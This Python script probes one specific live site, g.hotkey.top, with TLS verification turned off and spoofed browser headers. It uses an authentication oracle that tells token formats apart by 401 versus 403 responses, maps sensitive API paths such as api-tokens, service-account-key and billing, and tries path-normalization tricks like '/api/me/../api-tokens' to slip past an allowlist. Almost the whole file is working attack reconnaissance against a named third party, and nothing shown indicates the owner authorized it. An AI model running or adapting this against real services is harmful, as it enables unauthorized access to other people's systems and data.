#!/usr/bin/env python3
# intent 244654: vks_ oracle (401 vs 403) + allowlist mapping on g.hotkey.top (read-only GET/POST, no writes)
import json, time, urllib.request, urllib.error, ssl
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
BASE = "https://g.hotkey.top"

def call(method, path, headers=None, body=None, timeout=25):
    h = {"User-Agent": UA, "Connection": "close", "Origin": BASE, "Referer": BASE + "/", "Accept": "*/*"}
    if headers: h.update(headers)
    data = None
    if body is not None:
        data = body.encode() if isinstance(body, str) else body
        h.setdefault("Content-Type", "application/json")
    req = urllib.request.Request(BASE + path, data=data, headers=h, method=method)
    t = time.time()
    try:
        r = urllib.request.urlopen(req, timeout=timeout, context=ctx)
        b = r.read(300000); code = r.status; hd = dict(r.headers)
    except urllib.error.HTTPError as e:
        code = e.code; b = e.read(300000); hd = dict(e.headers)
    except Exception as e:
        return 0, {}, "ERR " + str(e)[:200], round(time.time() - t, 2)
    return code, hd, b.decode("utf-8", "replace"), round(time.time() - t, 2)

def show(label, method, path, headers=None, body=None):
    code, hd, b, dt = call(method, path, headers, body)
    keep = {k: v for k, v in hd.items() if k.lower() in ("www-authenticate", "content-type", "content-length", "set-cookie", "x-request-id", "retry-after", "server")}
    print(f"### {label} | {method} {path} | hdrs={json.dumps(headers) if headers else ''} | body={body if body else ''}", flush=True)
    print(f"    -> {code} ({dt}s) {keep} | {b[:600]}", flush=True)
    return code, b

VKS32 = "vks_" + "a" * 32
VKS48 = "vks_" + "0" * 48
VKS64 = "vks_" + "deadbeef" * 8
VKS_SHORT = "vks_"
HEX32 = "a" * 32
HEX64 = "deadbeef" * 8

print("=== A. baseline anon ===", flush=True)
show("anon /api/me", "GET", "/api/me")
show("anon /api/health", "GET", "/api/health")
show("anon /api/accounts", "GET", "/api/accounts")

print("=== B. vks_ oracle: token formats ===", flush=True)
for lbl, tok in [("vks_+32a", VKS32), ("vks_+48zero", VKS48), ("vks_+64hex", VKS64), ("vks_ empty", VKS_SHORT), ("bare32hex", HEX32), ("bare64hex", HEX64)]:
    show(f"me Bearer {lbl}", "GET", "/api/me", {"Authorization": "Bearer " + tok})

print("=== C. vks_ oracle: header / query variants (fake token) ===", flush=True)
show("me X-API-Token", "GET", "/api/me", {"X-API-Token": VKS32})
show("me X-Api-Key", "GET", "/api/me", {"X-Api-Key": VKS32})
show("me ?token=", "GET", "/api/me?token=" + VKS32)
show("me ?api_token=", "GET", "/api/me?api_token=" + VKS32)
show("me ?access_token=", "GET", "/api/me?access_token=" + VKS32)
show("me Bearer vks_ + lowercase bearer", "GET", "/api/me", {"Authorization": "bearer " + VKS32})

print("=== D. allowlist map with fake vks_ ===", flush=True)
PATHS = [
    "/api/me", "/api/accounts", "/api/usage/summary", "/api/principal/members",
    "/api/reports/member-usage", "/api/accounts/1/usage/sync", "/api/accounts/1/terms/recheck",
    "/api/accounts/1/billing/restore", "/api/accounts/import-tokens",
    "/api/api-tokens", "/api/audit-logs", "/api/session", "/api/projects", "/api/service-account-key",
    "/api/billing-accounts", "/api/domains", "/api/managers", "/api/webhook-settings",
    "/api/gemini-test", "/api/settings/api-keys", "/api/nonexistent-path-xyz",
]
for p in PATHS:
    show("fake-vks " + p, "GET", p, {"Authorization": "Bearer " + VKS32})

print("=== E. allowlist vs path-normalization with fake vks_ ===", flush=True)
for p in ["/api/me/", "/api//me", "/API/ME", "/api/me;x", "/api/%6de", "/api/me/../api-tokens",
          "/api/accounts/1", "/api/accounts/1/", "/api/accounts/1/usage/sync/"]:
    show("fake-vks norm " + p, "GET", p, {"Authorization": "Bearer " + VKS32})

print("=== F. validator oracle: /api/gemini-test + anon config endpoints ===", flush=True)
show("anon GET /api/turnstile-config", "GET", "/api/turnstile-config")
show("anon GET /api/auth/google/config", "GET", "/api/auth/google/config")
show("anon POST /api/gemini-test {}", "POST", "/api/gemini-test", None, "{}")
show("anon POST /api/gemini-test {key:AIzafake}", "POST", "/api/gemini-test", None, json.dumps({"key": "AIzaSyFAKEfakeKEY0000000000000000000000"}))
show("anon GET /api/gemini-test", "GET", "/api/gemini-test")
show("anon GET /api/announcement/latest", "GET", "/api/announcement/latest")
print("DONE", flush=True)
